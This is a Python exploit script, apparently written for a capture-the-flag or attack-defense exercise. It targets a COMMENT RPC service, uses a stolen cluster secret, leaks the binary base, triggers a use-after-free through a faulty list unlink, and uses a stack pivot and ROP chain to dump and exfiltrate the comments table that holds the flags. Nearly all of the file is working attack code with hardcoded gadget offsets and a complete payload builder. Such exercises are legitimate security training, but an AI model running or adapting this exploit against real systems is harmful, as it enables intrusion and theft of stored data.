#!/usr/bin/env python3
"""v3 second stage: RCE inside the COMMENT service over RPC.

Chain (framed with the stolen cluster_secret, sid=COMMENT):

  1. THREAD_PUSH (op 4, v3) prepends a node to an in-memory singly linked
     list and returns the node's dispatch pointer -> COMMENT PIE base.
  2. a second THREAD_PUSH makes a two-node list; THREAD_DELETE (op 5) unlinks
     a NON-head node but, due to the unlink bug (only the head is relinked),
     leaves the predecessor's `next` pointing at the freed node -> UAF.
  3. THREAD_RENDER (op 6) reads a payload of the same heap chunk class as a
     node, so the RpcServer's payload vector reclaims the freed node with
     attacker bytes. The list walk reaches it and calls
     `node->render(node, out)` -> controlled indirect call.
     `blob` = comment_thread_pivot (`lea 0x1000(%rdi),%rsp; ret`) -> ROP.

The ROP dumps the comments table (flag bodies) via `db_dump_comments` and
exfiltrates it.

Offsets are for the current build; re-derive after any source change.
"""
import os, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

# ---- COMMENT v3 offsets (NO_STRIP, builder-matched) -----------------------
RENDER_PLAIN = 0xA7FE0
PIVOT        = 0xA6E90   # lea 0x1000(%rdi), %rsp ; ret
POP_RDI      = 0xA61AF
POP_RSI      = 0xA6D17
POP_RDX      = 0x18A853
WRITE_PLT    = 0xA3C70
DB_DUMP      = 0xA7920   # int db_dump_comments(char* out, size_t cap)
THREAD_BUF   = 0x3F75C0  # char g_thread_buf[1024]

THREAD_PUSH, THREAD_DELETE, THREAD_RENDER = 4, 5, 6
SID_COMMENT = 4


def _recvn(s, n, t=6):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed (%d/%d)" % (len(b), n))
        b += c
    return b


def _rpc(sock, secret, opcode, payload, rid=1):
    sock.sendall(radio.rpc_frame(secret, SID_COMMENT, opcode, payload, rid=rid))
    hdr = _recvn(sock, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(sock, plen) if plen else b""


def exploit(comment_host, comment_port, secret, token, exfil_fd=1, exfil_len=1024):
    tok = token.encode() if isinstance(token, str) else token
    tokf = tok.ljust(36, b"\x00")[:36]
    sock = socket.create_connection((comment_host, comment_port), timeout=8)

    b = _rpc(sock, secret, THREAD_PUSH, struct.pack("<Q36s256s", 1, tokf, b"a"))
    if b[0] != 0:
        raise RuntimeError("THREAD_PUSH#1 status %d" % b[0])
    leak = struct.unpack("<Q", b[1:9])[0]
    base = leak - RENDER_PLAIN

    _rpc(sock, secret, THREAD_PUSH, struct.pack("<Q36s256s", 2, tokf, b"b"))
    _rpc(sock, secret, THREAD_DELETE, struct.pack("<Q36s", 1, tokf))

    chain = b"".join(struct.pack("<Q", x) for x in [
        base + POP_RDI, base + THREAD_BUF,
        base + POP_RSI, exfil_len,
        base + DB_DUMP,
        base + POP_RDI, exfil_fd,
        base + POP_RSI, base + THREAD_BUF,
        base + POP_RDX, exfil_len,
        base + WRITE_PLT,
        base + POP_RDI,
    ])
    payload = (struct.pack("<Q", 1) + struct.pack("<Q", base + PIVOT) + tokf
               + struct.pack("<I", 0) + b"\x00" * (0x1000 - 56)
               + chain + b"R" * (0x1000 - len(chain)))
    assert len(payload) == 8192
    try:
        _rpc(sock, secret, THREAD_RENDER, payload)
    except Exception:
        pass
    return base


if __name__ == "__main__":
    import requests, subprocess
    HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
    PORT = int(os.environ.get("RADIO_PORT", "8083"))
    name = [n for n in subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
            if n.endswith("-v3-comment-1")][0]
    cip = [x for x in subprocess.check_output(["docker", "inspect", "-f",
        "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}", name]).decode().split()
        if x[:1].isdigit()][0]
    secret = radio.find_secret(3)
    s = requests.Session()
    u = "cmt%d" % int(time.time())
    s.post("http://%s:%d/register" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    r = s.post("http://%s:%d/login" % (HOST, PORT), json={"username": u, "password": "p"}, timeout=8)
    tok = s.cookies.get("session")
    base = exploit(cip, 9004, secret, tok)
    print("COMMENT base =", hex(base), "-> comments dumped to comment stdout (docker logs)")
